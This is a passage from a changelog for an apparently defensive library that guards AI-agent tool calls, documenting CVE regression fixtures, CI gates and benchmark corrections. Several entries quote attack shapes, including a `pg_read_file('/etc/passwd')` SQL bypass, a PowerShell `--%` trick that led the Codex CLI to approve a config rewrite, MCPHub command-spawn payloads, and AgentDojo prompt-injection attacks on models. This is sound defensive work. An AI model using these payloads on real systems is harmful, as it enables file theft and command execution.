  "untested" claim was wrong. Added a `Tested?` column that says which is which. The Layout
  table also read as an index while covering 9 of 33 files; it now says it is a selection
  and points at the generated, CI-gated `docs/cves/index.md`.

- **PydanticAI output sanitisation silently did nothing on 2.x.** `output_validate` was
  removed in PydanticAI 2.x (verified absent on 2.43.0 while `toolsets` still works), and
  `_maybe_attach_output_validate` returned quietly when it found no attribute. A caller with
  the default `attach_output_validate=True` therefore believed model output was sanitised
  when it was not. It now emits a `UserWarning` naming exactly what did not happen, and
  saying tool arguments are still validated so the warning is not misread as total failure.

- **Two latency tests failed on an idle machine.** `test_p99_under_1_5ms` and
  `test_meta_chain_under_2ms_p99` took the 99th value of a single 100-sample batch — the
  *second-worst* sample — so one scheduler hiccup decided the result. They failed 2 of 3
  clean runs and could redden CI with no code change, which is the worst kind of flake in a
  repo that gates on a green suite: it teaches you to ignore red. Both now take the best of
  five batches, with the measured distribution recorded inline
  (p50 0.704–0.716 ms; a loaded run gave batches [1.318, 1.346, 2.331, 3.433, 4.574] ms).
  The ceilings are unchanged and a 1.5x regression still fails.

- **Six stale or dangling references**, each pointing somewhere that does not exist:
  `CLAUDE.md` → `PRODUCTION_ROADMAP.md` (no such file, not in git history);
  `attest/signer.py` → "lands in v0.5.9 (issue #75)" (past v0.9.0; issue #75 404s);
  `sandbox_backend.py` → "tracked in #6" (closed 2026-05-03 without it landing);
  `docs/security/detour-hijacking.md` → "Open gap: #142" (closed 2026-08-17, and its
  cost-accounting bullet was answered by `AmplificationGuard` in v0.8.74 — the page now
  separates what shipped from what genuinely remains);
  `gen_cve_catalog.py` → `scripts/check_cve_catalog.py` (never existed; the gate is
  `gen_cve_catalog.py --check`);
  `ROADMAP.md` → "seven missing doc pages" (it is five — `policy_bundle.lock` and
  `kill-switch` both got pages on 2026-09-04, five days *before* that file was last edited).

- **Two unenforced automation claims.** `README.md` said the test badge is "regenerated from
  pytest on every release via `scripts/update_test_badge.py`"; no workflow has ever run it.
  It now says it is run by hand and names the gates that actually catch drift
  (`test_badge_version.py`, `test_numeric_claim_parity.py`). `ci.yml`'s `docs` job said
  "a broken internal link **or a nav/file mismatch** fails CI"; `mkdocs build --strict`
  exits 0 today with dozens of pages outside the nav, because that is an `INFO`, not a
  `WARNING`.

### Not changed, and why

- An audit flagged the badge's collected-vs-executed count as an off-by-one. It is not a
  defect: `tests/test_agentdojo_model_registry_shim.py` calls `pytest.importorskip` at
  *module* level, contributing 0 tests at collection and 1 skip at execution when the
  `[bench]` extra is absent. Verified directly, and recorded in
  `tests/test_badge_test_count_honesty.py` so the next person does not re-investigate it.
  The badge script is unchanged.

## [0.9.0] - 2026-09-12

### Added

- **Google ADK adapter — `integrations/google_adk.py`.** Google renamed Vertex AI to the
  Gemini Enterprise Agent Platform at Cloud Next '26 (announced 2026-04-22) and named ADK
  as that platform's code-first development kit. ADK had no agent-airlock adapter until
  now: `grep -rniI -E "google[-_ ]?adk|agent[-_ ]development[-_ ]kit"` over the tree
  returned nothing.

  `wrap_agent(agent, policy)` walks `agent.tools` and replaces each tool callable with the
  `@Airlock()`-decorated version. The tool contract the model sees is unchanged —
  `FunctionTool._get_declaration()` compares **equal** before and after the wrap, so name,
  description and `parameters_json_schema` all survive.

  The minor bump is because this is new public surface: `GoogleADKAdapter` and
  `GoogleADKMissingError` are now exported from the top-level namespace, and
  `[google-adk]` is a new extra pinning `google-adk>=2.0,<3.0`.

- **The reason it is an adapter and not a documentation page.** ADK injects a
  `tool_context` argument into any tool that asks for one. A bare `@Airlock()` on such a
  tool fails **at decoration time**, before any call happens:

  ```
  pydantic.errors.PydanticSchemaGenerationError: Unable to generate pydantic-core
  schema for <class 'google.adk.agents.context.Context'>
  ```

  `Airlock` validates through `pydantic.validate_call(strict=True)`, and `ToolContext` is
  an arbitrary type with no Pydantic schema. Since ADK supplies that argument and the model
  never does, the adapter relaxes exactly those runtime-injected parameters
  (`ADK_INJECTED_PARAMS`, mirroring ADK's own `FunctionTool._ignore_params`) and leaves
  every model-supplied parameter under strict validation. A negative-control test asserts
  the bare decorator still fails, so if `Airlock` ever grows arbitrary-type tolerance the
  suite says so rather than quietly carrying a redundant shim.

  Relaxing the annotation is safe because ADK drops those parameters by **name**, never
  building a schema for their type. That is asserted against real ADK rather than assumed.

- **What the adapter does not guard, reported rather than skipped.** `BaseToolset`
  (including MCP toolsets) rebuilds its tools per call through an `async get_tools`, so
  there is no static callable to rewrite; ADK built-ins such as `GoogleSearchTool` execute
  model-side and have no local callable at all. Both raise a `UserWarning` naming the
  entry. Silence is the wrong default for a deny-by-default layer: a user who believes a
  toolset is guarded when it is not is worse off than one who is told.

### Verified against

- **`google-adk` 2.9.0**, published 2026-09-10 — the release every structural fact in the
  module was introspected against, not recalled: `LlmAgent.tools` as the tool collection
  (`list[Callable | BaseTool | BaseToolset]`, with bare callables kept bare),
  `FunctionTool.func` as the user callable, `BaseToolset.get_tools` being async, and
  `_ignore_params == ['tool_context', 'input_stream']`.

  A user on a different ADK version gets a `UserWarning` at `wrap_agent` time and **no
  hard failure** — the surface relied on is the `tools` list walk.
  `SUPPORTED_GOOGLE_ADK_VERSIONS` carries the verified set.

- The two tests that compare against the real ADK declaration builder run wherever the
  `[google-adk]` extra is installed and skip where it is not, so the claim is
  machine-checked on an install that can actually check it. The other 30 run against stubs
  with no ADK present, matching how `integrations/pydantic_ai.py` is tested.

### Changed

- Adapter-shipped framework count **11 → 12** in the README's honest-split paragraph, its
  Complete Examples table, `docs/adapters.md`, and the
  `_ADAPTER_SHIPPED_MODULES` tuple in `tests/test_readme_framework_claims.py` that gates
  the number. `[all]` now includes `google-adk`.

## [0.8.91] - 2026-09-09

### Fixed

- **The AgentDojo Together arm could never have run, and both the README and ROADMAP said
  it could.** ROADMAP's "Now" item stated the cross-family widening "is gated on API
  budget, not on code" and that "Together is wired"; the README repeated the second half.
  The first was false and the second was half true.

  `model_registry_shim._infer()` had no Together branch. Together serves open models under
  an `org/model` slug, and every such id fell through to the function's Anthropic default:

  ```
  meta-llama/Llama-3.3-70B-Instruct-Turbo  ->  ('anthropic', 'Claude')
  mistralai/Mixtral-8x7B-Instruct-v0.1     ->  ('anthropic', 'Claude')
  ```

  Two silent failures follow. The run would be built against `anthropic.Anthropic()`
  instead of Together's OpenAI-compatible endpoint — so the arm could not reach Together at
  all. And the `tool_knowledge` attack, which addresses the model by
  `MODEL_NAMES[model_id]`, would address a Llama model as **"Claude"** — a differently
  worded attack whose ASR is not comparable to the arm it was meant to sit beside. That is
  the exact class of meaningless-but-plausible number the shim's own docstring says it
  exists to prevent for Claude ids. `ensure_registered()` compounded it by auto-registering
  only ids starting with `claude`, so `--model meta-llama/…` registered nothing and
  `ModelsEnum(...)` raised first.

  Everything downstream of the registry was genuinely wired, which is why the claim looked
  true: agentdojo 0.1.35 supports `together` / `together-prompting`, `_MODEL_PRICES` carries
  Together list prices, and the OpenAI-SDK cost hook meters Together because Together is
  OpenAI-compatible. The one missing link was the registry branch — the component that has
  to put the id in the table.

  `_infer()` now routes `org/model` slugs to `together` with per-family self-names,
  reproducing agentdojo's own `Mixtral` and `AI assistant` entries rather than inventing
  them, and `ensure_registered()` auto-registers slugs. A bare unrecognised id still
  requires explicit `--register-model`, so a typo fails loudly instead of being invented as
  a new model. Eight regression tests; removing the branch fails seven of them.

  The Anthropic path was verified and needed no change: all four ids in
  `DEFAULT_CURRENT_CLAUDE` register with `provider=anthropic` and `self_name='Claude'`
  across all three agentdojo tables.

### Changed

- **README and ROADMAP now state the widening's real status.** The README's AgentDojo
  paragraph says plainly that **no cross-family run has happened** and that its numbers are
  still one family. ROADMAP's "Now" item keeps the same objective but carries a dated
  correction of the "gated on API budget, not on code" claim, and now says what is true:
  the code blocker is removed, so it is *now* gated on budget alone.

### Notes

- **The cross-family pilot did not run. Zero of three arms.** No `OPENAI_API_KEY`,
  `ANTHROPIC_API_KEY` or `TOGETHER_API_KEY` in the environment, and no `.env`. Recorded arm
  by arm under "Cross-family widening" in `benchmarks/agentdojo/RESULTS.md`, to the same
  rule `vs_gateway` is held to: an arm that did not run is named rather than dropped, and no
  date moves forward on work that did not happen. No partial arm, no cached replay, no
  estimate — and no claim that a first cross-family data point exists, because none does.

  In hindsight the ordering was fortunate. A pilot run before this fix would have returned a
  Together number produced by an attack addressing Llama as "Claude" — a result-shaped
  artifact that would have been published as the first cross-family data point.

- **One prerequisite remains before spending.** `_MODEL_PRICES` has no entry for the current
  Claude 4/5 ids the shim registers, nor for Together models beyond the two agentdojo ships.
  Unpriced models record `$0.00`, which `CostMeter` reports as unmeasured rather than free —
  but the arms would still come back with no dollar figure. List prices belong in the table
  before the run, so the recorded cost is a measurement and not a reconstruction.

- `benchmarks/` ships in neither the wheel nor the sdist (`[tool.hatch.build.targets.sdist]`
  includes only `/src`), so this fix changes nothing in the installed package. It is released
  because the README correction ships in the PyPI long_description.

## [0.8.90] - 2026-09-09

### Added

- **README has a `## License` section again.** It was removed in `a18dacf` (a README
  restructure) and never restored, so after the relicense the only statements were a badge
  and one comparison-table cell. It now names Apache-2.0, records the 2026-09-06 relicence
  and that earlier releases stay MIT under the terms they shipped under, repeats the
  `LICENSE` digest that is asserted on every test run, and states plainly that there is no
  paid tier and nothing behind a licence gate.

### Changed

- **`make check-docs` builds outside the repo.** `mkdocs build --strict` defaults to
  `./site/`, leaving ~8M of gitignored HTML in the working root between runs. Beyond being
  stale, it was actively misleading tooling: anything that classifies a project by scanning
  for `*.html` within a few levels read this Pydantic-only Python library as a web app. The
  target now builds to `$TMPDIR/agent-airlock-mkdocs-check`. CI invokes `mkdocs` directly on
  a throwaway runner and is untouched, so this changes local hygiene only.

- **ToolPrivBench re-run and re-dated: 2026-08-17 → 2026-09-08.** 100 scenarios, over-priv
  100.0% blocked, low-priv 100.0% allowed, OPUR 100.0% → 0.0% — reproduced exactly. The
  harness is deterministic and offline (`scenarios.py`: "No network access"), so it is free
  to re-run every release rather than left to age against the 30-day claim gate. Recorded as
  a dated block in `benchmarks/toolprivbench/RESULTS.md`.

### Fixed

- **The native-gateway benchmark can no longer be re-run, and that is now written down.**
  `docker mcp` moved v0.42.1 → v0.43.3. The harness catalog
  (`airlock-bench-catalog.yaml`, `version: 3`) still loads and the gateway still starts, but
  it now discovers `0 tools listed in 19.125µs`, so there is no `tools/call` surface for the
  corpus and `regen.py` times out on `initialize`. v0.43.3's own `catalog create` calls a v3
  file a *legacy* catalog, so this is a schema migration on Docker's side — the daemon, the
  plugin and the echo-oracle image all built and ran.

  **Nothing was dated forward.** `gateway_measurement.json` is byte-identical after the
  failed attempt and the README marker stays at 2026-08-17, so the row will trip
  `check_benchmark_freshness --release` on **2026-09-16**. Advancing the date would have
  been precisely the dishonesty that gate exists to catch. Re-enabling the row means
  migrating the catalog and re-validating a head-to-head against a *newer* gateway build —
  a new measurement that may return a different number, which would itself be the finding.
  Recorded in `benchmarks/vs_gateway/RESULTS.md`.

### Housekeeping

- Eight merged local branches and two merged remote branches deleted; only `main` and
  `gh-pages` remain. No open issues, no open PRs.

## [0.8.89] - 2026-09-08

### Added

- **`StdioCommandInjectionGuard` refuses shell stop-parsing tokens (CVE-2026-19591,
  CVSS 8.8, CWE-150).** PowerShell's `--%` stops the parser: everything after it goes
  to the native command verbatim, so an argv-shaped safety scan stops describing what
  will actually run. In CVE-2026-19591 the OpenAI Codex CLI's own command-safety parser
  lowered PowerShell AST elements into argv-like words, disagreed with PowerShell about
  that token, and approved a file-writing command without asking — a chain ending in a
  rewritten Codex config launching an attacker-controlled MCP server.

  This is not a new guard and not a new module. It is the failure mode the v0.7.6 guard
  already existed to prevent, missing the one token that breaks the model.

  **Two design decisions are pinned by tests rather than left to be inferred:**

  - **Whole-element matching, not substring.** `--%` is the stop-parsing token only when
    it stands alone, so it is *not* in `DEFAULT_SHELL_METACHARS` — that set is matched by
    substring, which would deny `date +--%Y`, `curl -w '--%{http_code}'` and
    `git log --pretty=--%h` while blocking nothing extra. It lives in a new
    `DEFAULT_STOP_PARSING_TOKENS` instead, and a test asserts it stays out of the
    metachar set so a later "simplification" fails loudly.
  - **Checked before the metachar walk.** Once the token appears, a metachar verdict over
    the remaining elements answers a question about a command line the shell will not
    build. A payload carrying both must report the token; a negative control asserts a
    metachar alone still reports as a metachar.

  Upstream took the same position — openai/codex#22643 treats stop-parsing forms as
  *unsupported* rather than adding a character to a denylist.

  API, all additive: `StdioCommandInjectionVerdict.DENY_STOP_PARSING_TOKEN`,
  `StdioCommandInjectionDecision.matched_stop_parsing_token` (defaulted, so the three
  existing construction sites and any positional caller are unaffected),
  `DEFAULT_STOP_PARSING_TOKENS`, and a `stop_parsing_tokens=` constructor argument
  defaulting to that set. Pass `frozenset()` to opt out where no PowerShell is reachable.
  Operators on `mcp_stdio_command_injection_preset_defaults` or the Flowise preset get it
  without changing anything.

- **A gate on the relicense's own checksum claim.** `TestLicenseChecksumClaim` in
  `tests/test_numeric_claim_parity.py` hashes `LICENSE` and compares it to the digest and
  line count the changelog publishes. See Fixed.

### Fixed

- **v0.8.87 published a wrong sha256 for `LICENSE`.** The relicense entry told readers the
  Apache-2.0 text is "202 lines, sha256 `cfc7749b…`". The line count was right; the digest
  was not, and never had been — `LICENSE` has not changed since `dfa398c` and has always
  hashed to `d102e62d1a9e4c6b5030334eb87c41e54ca35533e4bcbe5c6833e06cd29b33cb`.

  A reader who ran `shasum -a 256 LICENSE` — the only reason to publish a digest — got a
  mismatch, and the reasonable conclusion was that the licence file had been tampered
  with. Corrected in place, because a wrong digest is an error in the record rather than a
  record of what shipped, and now asserted by a test with a negative control. The
  half-right claim is the lesson: verifying the easy half is not verifying the claim.

### Changed

- **CVE queue: three of the four remaining issues dispositioned.** CVE-2026-19591 (#159)
  ships the guard change above. The other two close as out of scope, with the reason in
  `tests/cves/README.md` where it is checkable rather than only in an issue comment:

  - **CVE-2026-18486** (#160, IBM ContextForge MCP Gateway ≤ 1.0.7, CWE-200) — jq-filter
    evaluation leaking `JWT_SECRET_KEY` and database credentials, used to forge admin
    tokens. **No public source states the filter shape**: IBM's bulletin is the only
    disclosure, there is no GHSA and no upstream advisory, and the remediation is "upgrade
    and rotate credentials". The exposure is of the gateway's own secrets from inside its
    evaluator, not a value passing through a tool call. A guard would have to invent the
    threat shape, and a guessed pattern is worse than none.
  - **CVE-2026-85620** (#161, Postgres MCP Pro 0.3.0, CWE-863) — `SafeSqlDriver` checks
    function names only on `FuncCall` AST nodes, so a function in a `FROM` clause parses
    as `RangeFunction`, sits in `ALLOWED_NODE_TYPES`, and is never name-checked:
    `SELECT * FROM pg_read_file('/etc/passwd')` returns the file while
    `SELECT pg_read_file(...)` is blocked. This one *does* leave an argument at the
    boundary, so the refusal needs a better reason than "out of scope": catching it
    requires a real SQL parser, the Pydantic-only core forbids that dependency, and a
    regex approximation would be **precisely the defect this CVE is** — a validator that
    covers some syntax positions and silently misses others. Shipping that would be
    reproducing the bug and calling it a guard.

- Regression suite: 39 → 40 modules, 32 → 33 CVE-numbered.

### Verified, not changed

- **The MIT → Apache-2.0 relicense is complete.** A word-boundary sweep
  (`git ls-files -z | xargs -0 grep -nIE '\bMIT\b'`) over every tracked file returns nine
  hits: eight in `CHANGELOG.md` (the relicense entry itself and two historical entries,
  all deliberately unrewritten) and `benchmarks/harness_injection/fixture.py:132`, the
  fictional README inside a prompt-injection fixture, where editing it would change
  benchmark input. Badge, `CONTRIBUTING.md`, `pyproject.toml` classifier and `license`,
  and `.claude-plugin/plugin.json` all read Apache-2.0; there is no `CITATION.cff`, no
  SPDX header anywhere in the tree, and no `docs/` page stating a licence. Nothing was
  changed for its own sake.

  A bare `grep MIT` reports 45 hits. The other 36 are `NEAR_LIMIT`, `RATE_LIMITED`,
  `MITRE`, `GRACE_COMMITS`, `ADMITTED`, `SUBMITTED` and `LIMIT` — editing on that number
  would corrupt unrelated code.

## [0.8.88] - 2026-09-08

### Added

- **CVE-2026-79748 (CRITICAL, CVSS 9.9) regression fixture — the spawn half.**
  MCPHub before 0.12.15 exposes `POST /api/servers` and `PUT /api/servers/:name`,
  which write an MCP server configuration and immediately spawn its stdio process
  via `child_process.spawn`. Authentication is required but no authorization check
  restricts the endpoints to admins, and neither `command` nor `args` is
  allowlisted, so any authenticated non-admin reaches command execution as
  MCPHub's OS user — commonly root in the published Docker image.

  `tests/cves/test_cve_2026_79748_mcphub_spawn_config.py` is a **second-defence
  fixture against the existing `McpSubprocessArgInjectionGuard`, not a new guard**:
  the create body, the update body, a program smuggled through `args[0]`, and a
  `NODE_OPTIONS` env primitive are all refused, and the operator's real
  `npx`-launched server still registers.

  **What it does not cover is stated in the fixture, not implied.** The assigned
  weakness is **CWE-862 Missing Authorization** — the same class as CVE-2026-33032
  and CVE-2026-23744, both already recorded out-of-scope. Nothing here can add an
  admin check to an Express route that never calls into this library. A
  `TestScopeBoundary` class asserts that the guard cannot distinguish an admin
  caller from a non-admin one, and that the preset's `cves` tuple is *not* extended
  to name this CVE: the preset addresses CVE-2026-42271, and it refuses this CVE's
  payload without addressing this CVE. Those are different claims. `Airlock fit`
  is published as **Partial**.

  One detail worth pinning, and now pinned by a test: CWE-862 is not in the
  watcher's `ARGUMENT_SHAPED_CWES`, so the CWE signal alone would have dropped the
  highest-severity record the watcher has ever seen into the run-summary list
  instead of opening an issue. The literal string `child_process` in the NVD
  description is what admitted it. Dropping the sink-word signal would have cost a
  CRITICAL.

  Advisory: <https://github.com/samanhappy/mcphub/security/advisories/GHSA-mx89-jjx9-gjr8>

- **`tests/cves/README.md` now says why one missing-authorization CVE is tested
  and two are not.** Three entries now carry CWE-862 and land in different tables;
  the deciding factor is the primitive the missing check hands the attacker, not
  the CWE. Written down next to the out-of-scope table rather than left to be
  inferred.

### Changed

- **The repository `homepage` field is set to
  <https://sattyamjjain.github.io/agent-airlock/>.** It was null while
  `has_pages` was true and PyPI already advertised the docs site, so the sidebar
  link was missing on the one surface most visitors land on first.

### Notes

- **The Apache-2.0 relicense already reached PyPI in 0.8.87; this release is not
  what carries it.** Recorded here because the opposite is easy to assume from the
  commit order. `dfa398c` (the relicense) is an ancestor of tag `v0.8.87`, and the
  published artifact confirms it independently of any build log: installing
  `agent-airlock==0.8.87` from PyPI into a clean venv reports
  `License-Expression: Apache-2.0`, the classifier
  `License :: OSI Approved :: Apache Software License`, and ships
  `agent_airlock-0.8.87.dist-info/licenses/LICENSE` opening "Apache License /
  Version 2.0, January 2004". A word-boundary sweep
  (`git ls-files -z | xargs -0 grep -nIE '\bMIT\b'`) finds exactly one surviving
  `MIT` outside `CHANGELOG.md` — `benchmarks/harness_injection/fixture.py:132`,
  the synthetic prompt-injection fixture that is deliberately left alone. A naive
  `grep MIT` reports roughly thirty more, all of them `RATE_LIMIT`, `NEAR_LIMIT`,
  `MITRE`, `ADMITTED`, `SUBMITTED` and `LIMIT 1`; acting on that number would edit
  unrelated code.

- **`cve-deferred` was not applied to #157 and #159, and that is deliberate.**
  `open_untriaged_count()` in `scripts/cve_watcher.py` counts open `cve-response`
  issues that lack `cve-deferred`, so the label *removes* an issue from
  back-pressure. Both were dispositioned `in-scope-and-scheduled`, which
  `docs/cve-triage.md` defines as staying open until the work lands; `cve-deferred`
  belongs to `in-scope-and-deferred-until-<DATE>` (#160, #161), which carries a
  date. Labelling the CRITICAL as deferred would have silenced the only
  back-pressure the watcher had. #157 is closed by the fixture above; #159 stays
  open and scheduled. Separately, the CVE-catalog gate (`gen_cve_catalog.py`)
  parses `tests/cves/` docstrings and reads no GitHub label at all.

## [0.8.87] - 2026-09-06

### Added

- **Every block-rate corpus item now carries an OWASP Agentic slot, and the block
  rate is reported per slot.** Two artifacts described the same ten risks and never
  met: `agentic_coverage.yaml` asserted "Full" / "Partial" / "Monitor-only" in a
  `risk_name` string evidenced by a test path and never by a number, while
  `benchmarks/blockrate` published 100% over 106 malicious items with no OWASP
  dimension at all.

  `ToolCall` gains `owasp_asi` (`str | tuple[str, ...] | None`, default `None`, so
  nothing breaks). Over-privileged items inherit the id ToolPrivBench already
  crosswalks rather than re-deriving it, so the two benchmarks cannot drift apart.
  Items that map to two slots record both.

  **The honest finding is the empty rows.** Four of the ten slots have no corpus
  item at all and are published as explicit `n=0` rather than omitted:

  - **ASI07 Insecure Inter-Agent Communication** — n=0, not measured
  - **ASI08 Cascading Failures** — n=0, not measured, **and labelled `(Full)`**
  - **ASI09 Human-Agent Trust Exploitation** — n=0, not measured
  - **ASI10 Rogue Agents** — n=0, not measured

  ASI08 is the one that matters: a full-coverage claim resting on CircuitBreaker /
  RetryPolicy / rate-limit code with zero cascading-failure items behind it. It now
  says `not measured (n=0)` on its own row. One benign control (`benign-query`) is
  deliberately left unmapped and counted at the bottom rather than padded into a
  neighbouring row.

  Measured slots: ASI01 100.0% (n=20), ASI02 100.0% (n=22), ASI03 100.0% (n=21),
  ASI04 100.0% (n=23), ASI05 100.0% (n=5), ASI06 100.0% (n=20).

  `agentic_coverage.yaml` entries gain a `measured_block_rate` field (public schema),
  and a test asserts every `(Full)` row carries either a measurement or an explicit
  unmeasured marker — plus a live-run cross-check that the published number equals
  what the benchmark produces now.

- **`docs/cve-triage.md`** — what this library can and cannot guard, and the
  disposition vocabulary every `cve-response` issue is closed with. Linked from
  `SECURITY.md` and from the watcher's issue template.

### Changed

- **CVE watcher now separates argument-shaped candidates from triage-required
  records.** Its first 48 hours produced ten issues — nine HIGH, one CRITICAL — of
  which six were dispositioned out of scope: five server-side authorization defects
  and one DNS-rebinding TOCTOU inside a gateway, none of them things a tool-call
  contract layer is in the path of.

  The fix is not a narrower keyword feed; all ten were genuine MCP-ecosystem CVEs, so
  tightening relevance would have dropped true positives to solve a volume problem.
  `classify_shape()` splits on **shape** instead — a sink word in the description or
  an argument-shaped CWE (77/78/88/94/95/116/150/502/1336) marks a record
  `cve-candidate` and opens an issue; everything else is listed in the run summary and
  not filed, while staying in the dedup state so nothing is lost. Per-run cap lowered
  from 5 to 3. The criterion is written down in `docs/cve-triage.md` and pinned by a
  test that replays all ten of those first CVEs with the disposition a human gave each
  one, asserting the classifier would have opened **four** issues rather than ten.

- **README no longer loads a third-party animated SVG.** The header fetched
  `readme-typing-svg.demolab.com` on every page view of a library whose pitch is that
  it makes no network calls in the guard path, and the animated tagline sat above the
  line that explains the product. Replaced with static markdown; the wedge line is now
  the first thing rendered. Badges kept.

### Added

- **Dockerfile + `docker-sandbox` CI job — the four `docker`-marked tests now actually
  run.** They never could before. `DockerBackend` executes its payload with
  `network_mode="none"` and the generated in-container script opens with
  `import cloudpickle`, which a stock `python:3.11-slim` does not have and cannot
  install with no network. Worse, cloudpickle serializes the test helpers **by
  reference** (a ~111-byte payload naming
  `tests.test_sandbox_backend_docker_integration`), so the container has to import
  the test module itself — and therefore `pytest` and `agent_airlock` too.

  Measured, not assumed: against `python:3.11-slim`, 3 of the 4 fail with
  `ModuleNotFoundError: No module named 'cloudpickle'`; against the image built here,
  4 pass. The image bakes in the package, pytest, cloudpickle and the `tests/`
  package, and drops root.

  The tests take the image from `AIRLOCK_DOCKER_TEST_IMAGE` (default
  `agent-airlock-sandbox:local`) and skip with a build hint when it is absent. The CI
  job is separate from `test` so a daemon outage cannot redden the matrix, and it
  asserts `4 passed` rather than trusting a green exit — `_skip_unless_docker` would
  otherwise let the job pass having executed nothing.

  No `docker-compose.yml`: only one service is involved. The test runner stays on the
  host and the backend spawns containers itself.

- **CVE watcher (`.github/workflows/cve-watcher.yml` + `scripts/cve_watcher.py`).**
  Polls NVD's keyword feed every 6 hours, diffs against this repo's ledger
  (`docs/cves/index.md` plus the `tests/cves/` filenames) and against existing
  `cve-response` issues open *and* closed, and files a triage issue for anything new.

  The mechanism is shared with the sibling repo `agent-audit-kit`, where these
  lessons were learned in production; the content is this repo's own. Query keywords
  and the description-corroboration filter are derived from what `docs/cves/`
  actually tracks — which is why `langchain`/`langgraph` are **absent** despite the
  LangChain integrations: the CVE catalog contains no LangChain advisory, so querying
  for them would file issues this repo has no guard story for.

  Carries over the false-positive guards that matter: NVD's `keywordSearch` matches
  indexed fields, so a bare "mcp" returns NVIDIA nForce chipset CVEs, and
  AI-authored-patch attribution lines mean bare "claude" cannot count on its own.
  Both are asserted in `tests/test_cve_watcher.py`.

  Explicitly **not** a release gate — `publish.yml` does not block on open issues and
  this does not add such a gate. The per-run and queue-depth caps exist only so one
  vendor's advisory batch cannot become forty issues; held-back CVEs are never
  recorded as filed, so they resurface on a later run.

- **`docs/adapters.md`** — documents the commerce-adapter contract: the
  `CommerceAdapter` Protocol, the `(agent_id, counterparty, amount_cents)` triple,
  the per-vendor coercion table, what a new adapter must implement, and a worked
  example that runs as written.

  Two findings are recorded rather than papered over. First, scope:
  `integrations/adapters/` is not the framework integration surface — it is three
  payload normalizers serving `AgentCommerceCaps` and nothing else. The framework
  surface is the 21 modules in `integrations/` plus `mcp.py`. Second, the contract
  is half-wired: `register_adapter()` consumes only `.name` (for ledger
  attribution), and nothing under `src/` ever calls `parse_request`. Callers invoke
  it themselves and pass the triple to `check_and_debit`. The Protocol reads as
  though the engine consumes it; it does not.

### Changed

- **Relicensed from MIT to Apache License 2.0.** `LICENSE` is now the canonical
  Apache-2.0 text (202 lines, sha256
  `d102e62d1a9e4c6b5030334eb87c41e54ca35533e4bcbe5c6833e06cd29b33cb`) with the
  appendix boilerplate filled in as `Copyright 2026 Sattyam Jain`. `pyproject.toml`
  carries `license = "Apache-2.0"` and the Apache classifier, and the built wheel's
  metadata reports `License-Expression: Apache-2.0` with the LICENSE packaged.

  Every downstream statement of the licence moved with it, so nothing keeps telling
  readers MIT: the plugin manifest, CONTRIBUTING's contributor grant, the README and
  docs badges, the README comparison table, the two benchmark packages, and the
  distribution/launch drafts.

  Two MIT strings are deliberately left alone. The CHANGELOG entries under earlier
  releases are a record of what shipped at the time and are not rewritten. The `MIT`
  in `benchmarks/harness_injection/fixture.py` is fabricated content inside a
  synthetic README used as a prompt-injection fixture — it describes a fictional
  repository, not this one, and editing it would change benchmark input.

  Provenance, since a relicence turns on who holds copyright:
  `git log --format='%an' | sort -u` returns two identities — `Sattyam jain
  <sattyamjain96@gmail.com>` (121 commits) and `sattyamj-attri
  <sattyam.jain@attri.ai>` (81). Both are the same person, no third party has
  authored or been credited on a commit, and the sole author confirmed the work is
  not employer-owned before the relicence was applied.

### Fixed

- **`docs/cves/index.md` claimed a CI gate that did not exist.** Since it was
  written the catalog has told readers "CI runs `python3 scripts/gen_cve_catalog.py
  --check` on every PR, so the catalog and the tests stay in lockstep." No workflow
  ran it, and no Makefile target exposed it. `test_cve_catalog_gate.py` gates the
  committed file's *row count*, so a drifted title, CVSS or advisory URL inside a
  `tests/cves/` docstring would have shipped with the catalog silently stale.

  Fixed by making the claim true rather than by deleting it: `make
  check-cve-catalog` now exists and the `docs` CI job runs
  `gen_cve_catalog.py --check`. The catalog was already in sync, so the gate is
  green on arrival — it closes a hole rather than reporting one.

  Three tests keep it honest: the documented claim must be backed by a workflow
  that actually invokes it, the make target must exist, and the committed catalog
  must match the generator. The first was written wrong on the first attempt — it
  matched the string inside the explanatory YAML *comment*, so it would have kept
  passing after someone deleted the `run:` line. A negative control caught it; it
  now strips comment lines and fails correctly when the step is removed.

## [0.8.86] - 2026-09-04

> Deliberately undated and unbumped: `pyproject.toml` stays at the released `0.8.85`.
> Bumping here has no green state — see "the two gates were not jointly satisfiable" below.

### Fixed

- **`check_registry_parity.py` condition 3 now checks existence, not distance.** It was
  added on 2026-09-03 with `MAX_DOCUMENTED_AHEAD = 1`, and the commit that added it
  reproduced the exact failure it was written for: `pyproject.toml` bumped to `0.8.85`, a
  dated `## [0.8.85] - 2026-09-03` section written, no tag cut — passing its own gate. The
  repo spent a second consecutive day one dated release ahead of its own tag, and a human
  found it, not CI.

  The threshold was measuring the wrong property. **A dated CHANGELOG heading is a claim
  that a version shipped, and the check on a claim is whether the artifact backing it
  exists — not how far away it is.** Distance cannot separate a thirty-second publishing
  window from a release nobody cut: both are exactly one ahead. Existence can. Every dated
  `## [x.y.z] - YYYY-MM-DD` heading must now have a matching `vX.Y.Z` tag, with no
  allowance, and the three pre-discipline versions (`0.1.0`, `0.1.1`, `0.3.0`) are
  grandfathered by name in a frozen set rather than by a threshold that also hides live
  drift. Checking every heading rather than only the newest also closes a hole the maxima
  comparison had: a gap *below* the tag line was invisible.

- **The two gates were not jointly satisfiable, which is why the state kept recurring.**
  `check_changelog_heading.py` requires the declared version to carry a dated heading, so
  bumping `pyproject.toml` forced a dated section to be written — which is precisely the
  untagged-claim state condition 3 now fails. Verified both directions on 2026-09-04:
  bumping to `0.8.86` with entries under `[Unreleased]` fails `check_changelog_heading`;
  bumping and dating `[0.8.86]` without a tag fails `check_registry_parity`. The allowance
  therefore moved to where the in-flight state actually lives: `pyproject.toml` may run one
  release past the newest tag **only while its section is still `[Unreleased]`**
  (`MAX_UNRELEASED_AHEAD`). Feature work no longer bumps the version; the release commit
  bumps, dates and tags together via `git push --atomic origin main vX.Y.Z`. The procedure
  is in the module docstring, because a gate whose remedy is undocumented gets switched off.

  21 new tests, including the 2026-09-04 and 2026-09-02 states as explicit regressions. The
  boundary assertion that permitted this bug was inverted rather than deleted, so the
  record of what changed survives in the suite.

- **The condition added in v0.8.85 had a false positive that blocked its own first
  release.** `publish.yml` checks out the release tag alone, so `git tag --list` returns a
  single version there. Checking *every* dated heading against that set reported 113
  sections as untagged against a complete and correct history, and refused to publish
  v0.8.86 thirty seconds after the gate shipped.

  The condition was right; its unstated assumption that the tag set is complete was not.
  **A tag set only vouches for the range it covers**, so headings below the oldest tag
  present are now skipped — about those, that checkout knows nothing. This is the same
  leniency the rest of the gate already applied to an unreachable registry and a shallow
